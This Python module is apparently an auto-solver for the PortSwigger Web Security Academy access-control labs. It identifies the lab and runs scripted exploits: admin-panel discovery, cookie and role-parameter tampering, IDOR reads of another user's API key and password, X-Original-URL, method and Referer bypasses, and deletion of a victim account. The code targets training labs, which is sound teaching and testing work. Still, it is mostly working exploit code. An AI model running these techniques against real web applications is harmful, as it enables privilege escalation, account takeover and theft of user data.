"""
PortSwigger Web Security Academy — Access Control lab auto-solver.

Given a lab URL, we:
  1. Identify which of the 13 BAC labs it is (from the page title/banner).
  2. Run that lab's precise solve sequence (these are deterministic).
  3. Verify the lab's status widget flipped to "is-solved".

Standard lab credentials:
  - low-priv user:  wiener / peter
  - victim to delete: carlos
Some labs hand you administrator creds inside the lab itself; those solvers
discover what they need at runtime.

This module is self-contained on top of core.http so it can be used both
standalone and from the main engine.
"""
from __future__ import annotations

import re
from dataclasses import dataclass
from typing import Callable, Optional
from urllib.parse import urljoin, urlsplit

from bs4 import BeautifulSoup

from ..core.http import HttpClient
from . import portswigger_probe as probe


WIENER = ("wiener", "peter")
CARLOS = "carlos"

# Markers in the lab status widget (regex fallback only; we prefer the probe's
# precise widget parser in is_solved()).
_SOLVED_RE = re.compile(r"is-solved|Congratulations|solved the lab", re.I)


@dataclass
class SolveResult:
    lab: str
    solved: bool
    steps: list[str]
    notes: str = ""

    def __str__(self) -> str:
        flag = "SOLVED ✅" if self.solved else "NOT SOLVED ❌"
        body = "\n".join(f"   - {s}" for s in self.steps)
        return f"[{flag}] {self.lab}\n{body}" + (f"\n   note: {self.notes}" if self.notes else "")


class PortSwiggerLab:
    """Helper around a single lab instance."""

    def __init__(self, base_url: str, throttle: float = 0.0, proxy: Optional[str] = None,
                 user_agent: Optional[str] = None):
        self.base = base_url.rstrip("/")
        self.http = HttpClient(verify_tls=True, throttle=throttle, proxy=proxy,
                               user_agent=user_agent)
        self.steps: list[str] = []

    # ----- low-level helpers ------------------------------------------
    def url(self, path: str) -> str:
        return urljoin(self.base + "/", path.lstrip("/"))

    def log(self, msg: str) -> None:
        self.steps.append(msg)

    def get(self, path: str, **kw):
        return self.http.get(self.url(path), **kw)

    def post(self, path: str, **kw):
        return self.http.post(self.url(path), **kw)

    def get_csrf(self, path: str) -> Optional[str]:
        ex = self.get(path, allow_redirects=True)
        # Probe's find_csrf tolerates attribute reordering and single/double
        # quotes; fall back to the simple regex only if it comes up empty.
        token = probe.find_csrf(ex.body or "")
        if token:
            return token
        m = re.search(r'name="csrf"\s+value="([^"]+)"', ex.body or "")
        return m.group(1) if m else None

    def login(self, username: str, password: str) -> bool:
        csrf = self.get_csrf("/login")
        data = {"username": username, "password": password}
        if csrf:
            data["csrf"] = csrf
        ex = self.post("/login", data=data, allow_redirects=True)
        ok = "/login" not in urlsplit(ex.url).path and "log in" not in (ex.body or "").lower()[:500]
        self.log(f"login {username}: {'ok' if ok else 'FAILED'} (status {ex.status})")
        return ok

    def is_solved(self) -> bool:
        ex = self.get("/")
        # Precise: read the lab-status widget's state class via the probe.
        widget = probe.detect_lab_widget(ex.body or "")
        if widget["is_lab"]:
            return bool(widget["is_solved"])
        # Fallback for odd markup where the widget didn't parse.
        return bool(_SOLVED_RE.search(ex.body or "")) and "is-notsolved" not in (ex.body or "")

    # ----- lab identification -----------------------------------------
    def detect(self) -> Optional[str]:
        ex = self.get("/")
        body = ex.body or ""
        title = ""
        m = re.search(r"<title>(.*?)</title>", body, re.I | re.S)
        if m:
            title = m.group(1).strip().lower()
        # Banner sometimes carries the canonical name.
        bm = re.search(r"class=['\"]?title-container['\"]?>.*?<h2>(.*?)</h2>", body, re.I | re.S)
        banner = (bm.group(1).strip().lower() if bm else "")
        hay = f"{title} {banner}"
        for key, needles in _DETECT.items():
            if all(n in hay for n in needles):
                return key
        return None


# Title substrings that uniquely identify each lab (lowercase).
_DETECT: dict[str, list[str]] = {
    "unprotected_admin":            ["unprotected admin functionality"],
    "unprotected_admin_unpred":     ["unprotected admin functionality with unpredictable url"],
    "role_param":                   ["user role controlled by request parameter"],
    "role_profile":                 ["user role can be modified in user profile"],
    "userid_param":                 ["user id controlled by request parameter"],
    "userid_unpred":                ["user id controlled by request parameter, with unpredictable"],
    "userid_redirect_leak":         ["data leakage in redirect"],
    "userid_password_disclosure":   ["password disclosure"],
    "idor":                         ["insecure direct object references"],
    "url_based":                    ["url-based access control can be circumvented"],
    "method_based":                 ["method-based access control can be circumvented"],
    "multistep":                    ["multi-step process with no access control"],
    "referer_based":                ["referer-based access control"],
}
# Order matters: more specific keys must win. We re-check specific ones first.
_DETECT_ORDER = [
    "unprotected_admin_unpred", "unprotected_admin",
    "role_profile", "role_param",
    "userid_unpred", "userid_redirect_leak", "userid_password_disclosure", "userid_param",
    "idor", "url_based", "method_based", "multistep", "referer_based",
]


def _detect_ordered(lab: PortSwiggerLab) -> Optional[str]:
    ex = lab.get("/")
    body = (ex.body or "").lower()
    for key in _DETECT_ORDER:
        if all(n in body for n in _DETECT[key]):
            return key
    return None


# ======================================================================
#  Per-lab solvers. Each returns SolveResult.
# ======================================================================

def _delete_carlos_via(lab: PortSwiggerLab, admin_path: str) -> bool:
    """Most vertical-escalation labs finish by deleting carlos from /admin."""
    ex = lab.get(admin_path, allow_redirects=True)
    # Admin panel typically links to /admin/delete?username=carlos
    if f"username={CARLOS}" in (ex.body or "") or CARLOS in (ex.body or ""):
        del_ex = lab.get(f"/admin/delete?username={CARLOS}", allow_redirects=True)
        lab.log(f"GET /admin/delete?username=carlos -> {del_ex.status}")
        return lab.is_solved()
    return lab.is_solved()


def solve_unprotected_admin(lab: PortSwiggerLab) -> SolveResult:
    # robots.txt reveals admin panel path; default is /administrator-panel.
    robots = lab.get("/robots.txt")
    paths = re.findall(r"Disallow:\s*(\S+)", robots.body or "")
    lab.log(f"robots.txt -> {paths or 'none'}")
    candidates = paths + ["/administrator-panel", "/admin"]
    for p in candidates:
        ex = lab.get(p, allow_redirects=True)
        if ex.status == 200 and CARLOS in (ex.body or ""):
            lab.log(f"admin panel at {p}")
            _delete_carlos_via(lab, p)
            break
    return SolveResult("Unprotected admin functionality", lab.is_solved(), lab.steps)


def solve_unprotected_admin_unpred(lab: PortSwiggerLab) -> SolveResult:
    # Admin URL is disclosed in client-side JavaScript.
    home = lab.get("/")
    # The probe scans inline scripts first, then linked <script src> via the
    # fetch callback we inject (so all HTTP stays in the solver's session).
    admin_path = probe.extract_admin_path_from_js(
        home.body or "",
        fetch_fn=lambda src: lab.get(src).body or "",
    )
    lab.log(f"admin path from JS -> {admin_path}")
    if admin_path:
        _delete_carlos_via(lab, admin_path)
    return SolveResult("Unprotected admin functionality (unpredictable URL)",
                       lab.is_solved(), lab.steps)


def solve_role_param(lab: PortSwiggerLab) -> SolveResult:
    # Session cookie carries Admin=false; flip to true.
    lab.login(*WIENER)
    lab.http.session.cookies.set("Admin", "true")
    lab.log("set cookie Admin=true")
    _delete_carlos_via(lab, "/admin")
    return SolveResult("User role controlled by request parameter",
                       lab.is_solved(), lab.steps)


def solve_role_profile(lab: PortSwiggerLab) -> SolveResult:
    # Update-email API is JSON; inject "roleid":2.
    lab.login(*WIENER)
    csrf = lab.get_csrf("/my-account")
    # The email update endpoint is /my-account/change-email accepting JSON.
    payload = {"email": "test@test.com", "roleid": 2}
    ex = lab.post("/my-account/change-email", json_body=payload, allow_redirects=True)
    lab.log(f"change-email with roleid:2 -> {ex.status}")
    _delete_carlos_via(lab, "/admin")
    return SolveResult("User role can be modified in user profile",
                       lab.is_solved(), lab.steps)


def solve_userid_param(lab: PortSwiggerLab) -> SolveResult:
    # /my-account?id=carlos leaks carlos's API key.
    lab.login(*WIENER)
    ex = lab.get(f"/my-account?id={CARLOS}", allow_redirects=True)
    key = _extract_api_key(ex.body or "")
    lab.log(f"carlos API key -> {key}")
    if key:
        _submit_solution(lab, key)
    return SolveResult("User ID controlled by request parameter",
                       lab.is_solved(), lab.steps, notes=f"carlos key={key}")


def solve_userid_unpred(lab: PortSwiggerLab) -> SolveResult:
    # carlos's GUID is leaked in a blog post author link.
    lab.login(*WIENER)
    guid = _find_carlos_guid(lab)
    lab.log(f"carlos GUID -> {guid}")
    if guid:
        ex = lab.get(f"/my-account?id={guid}", allow_redirects=True)
        key = _extract_api_key(ex.body or "")
        lab.log(f"carlos API key -> {key}")
        if key:
            _submit_solution(lab, key)
    return SolveResult("User ID controlled by request parameter (unpredictable IDs)",
                       lab.is_solved(), lab.steps)


def solve_userid_redirect_leak(lab: PortSwiggerLab) -> SolveResult:
    # ?id=carlos 302-redirects to /login but the body still leaks the key.
    lab.login(*WIENER)
    ex = lab.get(f"/my-account?id={CARLOS}", allow_redirects=False)
    lab.log(f"GET ?id=carlos -> {ex.status} (reading pre-redirect body)")
    key = _extract_api_key(ex.body or "")
    lab.log(f"carlos API key from redirect body -> {key}")
    if key:
        _submit_solution(lab, key)
    return SolveResult("User ID controlled by request parameter (data leakage in redirect)",
                       lab.is_solved(), lab.steps)


def solve_userid_password_disclosure(lab: PortSwiggerLab) -> SolveResult:
    # administrator's password is pre-filled (masked) in their my-account page.
    lab.login(*WIENER)
    ex = lab.get("/my-account?id=administrator", allow_redirects=True)
    pw = _extract_password_value(ex.body or "")
    lab.log(f"administrator password -> {pw}")
    if pw:
        lab.login("administrator", pw)
        _delete_carlos_via(lab, "/admin")
    return SolveResult("User ID controlled by request parameter with password disclosure",
                       lab.is_solved(), lab.steps)


def solve_idor(lab: PortSwiggerLab) -> SolveResult:
    # Chat transcript IDOR: /download-transcript/1.txt belongs to another user.
    lab.get("/chat")
    found_pw = None
    for n in (1, 2, 3):
        ex = lab.get(f"/download-transcript/{n}.txt", allow_redirects=True)
        m = re.search(r"password[:\s]+is\s+([^\s.<]+)|password[:\s]+([A-Za-z0-9]{6,})",
                      ex.body or "", re.I)
        if m:
            found_pw = m.group(1) or m.group(2)
            lab.log(f"transcript {n}.txt leaked password -> {found_pw}")
            break
    if found_pw:
        # The transcript usually names the user (carlos).
        lab.login(CARLOS, found_pw)
    return SolveResult("Insecure direct object references", lab.is_solved(), lab.steps,
                       notes=f"pw={found_pw}")


def solve_url_based(lab: PortSwiggerLab) -> SolveResult:
    # /admin blocked; reach it via X-Original-URL header.
    probe = lab.get("/", headers={"X-Original-URL": "/admin"})
    lab.log(f"X-Original-URL:/admin -> {probe.status}")
    if "Admin interface" in (probe.body or "") or CARLOS in (probe.body or ""):
        # Delete carlos: POST/GET to / with X-Original-URL=/admin/delete and query username.
        ex = lab.get("/?username=carlos",
                     headers={"X-Original-URL": "/admin/delete"}, allow_redirects=True)
        lab.log(f"X-Original-URL:/admin/delete username=carlos -> {ex.status}")
    return SolveResult("URL-based access control can be circumvented",
                       lab.is_solved(), lab.steps)


def solve_method_based(lab: PortSwiggerLab) -> SolveResult:
    # Login as administrator (creds given in lab), learn the upgrade request,
    # then perform it as wiener with the method swapped (POST denied -> GET allowed).
    lab.login("administrator", "admin")  # lab default admin creds
    # Discover the role-management endpoint.
    csrf = lab.get_csrf("/admin")
    # As wiener now:
    lab2 = PortSwiggerLab(lab.base)
    lab2.login(*WIENER)
    csrf2 = lab2.get_csrf("/admin") or csrf
    # Canonical POST is blocked for wiener; try GET with params.
    ex = lab2.get(f"/admin-roles?username=wiener&action=upgrade",
                  allow_redirects=True)
    lab.steps.extend(lab2.steps)
    lab.log(f"GET /admin-roles?username=wiener&action=upgrade -> {ex.status}")
    return SolveResult("Method-based access control can be circumvented",
                       lab2.is_solved(), lab.steps)


def solve_multistep(lab: PortSwiggerLab) -> SolveResult:
    # The confirmation step of the admin upgrade lacks access control.
    lab.login(*WIENER)
    csrf = lab.get_csrf("/admin-roles") or lab.get_csrf("/admin")
    data = {"username": "wiener", "action": "upgrade", "confirmed": "true"}
    if csrf:
        data["csrf"] = csrf
    ex = lab.post("/admin-roles", data=data, allow_redirects=True)
    lab.log(f"POST /admin-roles confirmed=true as wiener -> {ex.status}")
    return SolveResult("Multi-step process with no access control on one step",
                       lab.is_solved(), lab.steps)


def solve_referer_based(lab: PortSwiggerLab) -> SolveResult:
    # Sub-action gated only by Referer pointing at /admin.
    lab.login(*WIENER)
    ref = lab.url("/admin")
    ex = lab.get("/admin-roles?username=wiener&action=upgrade",
                 headers={"Referer": ref}, allow_redirects=True)
    lab.log(f"GET upgrade with Referer:{ref} -> {ex.status}")
    return SolveResult("Referer-based access control", lab.is_solved(), lab.steps)


# ----- shared extraction helpers --------------------------------------
def _extract_api_key(body: str) -> Optional[str]:
    m = re.search(r"Your API Key is[:\s]*</?\w*>?\s*([A-Za-z0-9]{16,})", body, re.I)
    if m:
        return m.group(1)
    m = re.search(r'apikey[^A-Za-z0-9]{1,5}([A-Za-z0-9]{20,})', body, re.I)
    return m.group(1) if m else None


def _extract_password_value(body: str) -> Optional[str]:
    # Password sometimes rendered in an input value or text node.
    m = re.search(r'name="password"[^>]*value="([^"]+)"', body, re.I)
    if m:
        return m.group(1)
    m = re.search(r"password[:\s]+([A-Za-z0-9]{6,})", body, re.I)
    return m.group(1) if m else None


def _find_carlos_guid(lab: PortSwiggerLab) -> Optional[str]:
    # Walk blog posts; carlos authored one and his GUID is in the author link.
    home = lab.get("/")
    post_paths = re.findall(r'href="(/post\?postId=\d+)"', home.body or "")
    guid_re = re.compile(r"[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}")
    for p in post_paths:
        ex = lab.get(p)
        if CARLOS in (ex.body or "").lower():
            m = guid_re.search(ex.body or "")
            if m:
                return m.group(0)
    return None


def _submit_solution(lab: PortSwiggerLab, answer: str) -> None:
    # API-key labs are solved by submitting the key in the lab's "submit
    # solution" form. Discover the real action/field/csrf from the live page
    # via the probe; fall back to the canonical /submitSolution + answer.
    home = lab.get("/")
    form = probe.find_submit_solution_form(home.body or "")
    action = form["action"] if form else "/submitSolution"
    field = form["field"] if form else "answer"
    data = {field: answer}
    if form and form.get("csrf"):
        data["csrf"] = form["csrf"]
    ex = lab.post(action, data=data, allow_redirects=True)
    lab.log(f"submitSolution ({field} -> {action}) -> {ex.status}")


SOLVERS: dict[str, Callable[[PortSwiggerLab], SolveResult]] = {
    "unprotected_admin": solve_unprotected_admin,
    "unprotected_admin_unpred": solve_unprotected_admin_unpred,
    "role_param": solve_role_param,
    "role_profile": solve_role_profile,
    "userid_param": solve_userid_param,
    "userid_unpred": solve_userid_unpred,
    "userid_redirect_leak": solve_userid_redirect_leak,
    "userid_password_disclosure": solve_userid_password_disclosure,
    "idor": solve_idor,
    "url_based": solve_url_based,
    "method_based": solve_method_based,
    "multistep": solve_multistep,
    "referer_based": solve_referer_based,
}


def solve(base_url: str, throttle: float = 0.0, proxy: Optional[str] = None,
          user_agent: Optional[str] = None) -> SolveResult:
    """Detect the BAC lab at `base_url` and solve it."""
    lab = PortSwiggerLab(base_url, throttle=throttle, proxy=proxy, user_agent=user_agent)
    key = _detect_ordered(lab)
    if not key:
        return SolveResult("UNKNOWN", False, lab.steps,
                           notes="Could not identify this as a known BAC lab "
                                 "(title didn't match). Use scan mode instead.")
    if lab.is_solved():
        return SolveResult(key, True, ["already solved"], notes="lab was already solved")
    solver = SOLVERS[key]
    return solver(lab)
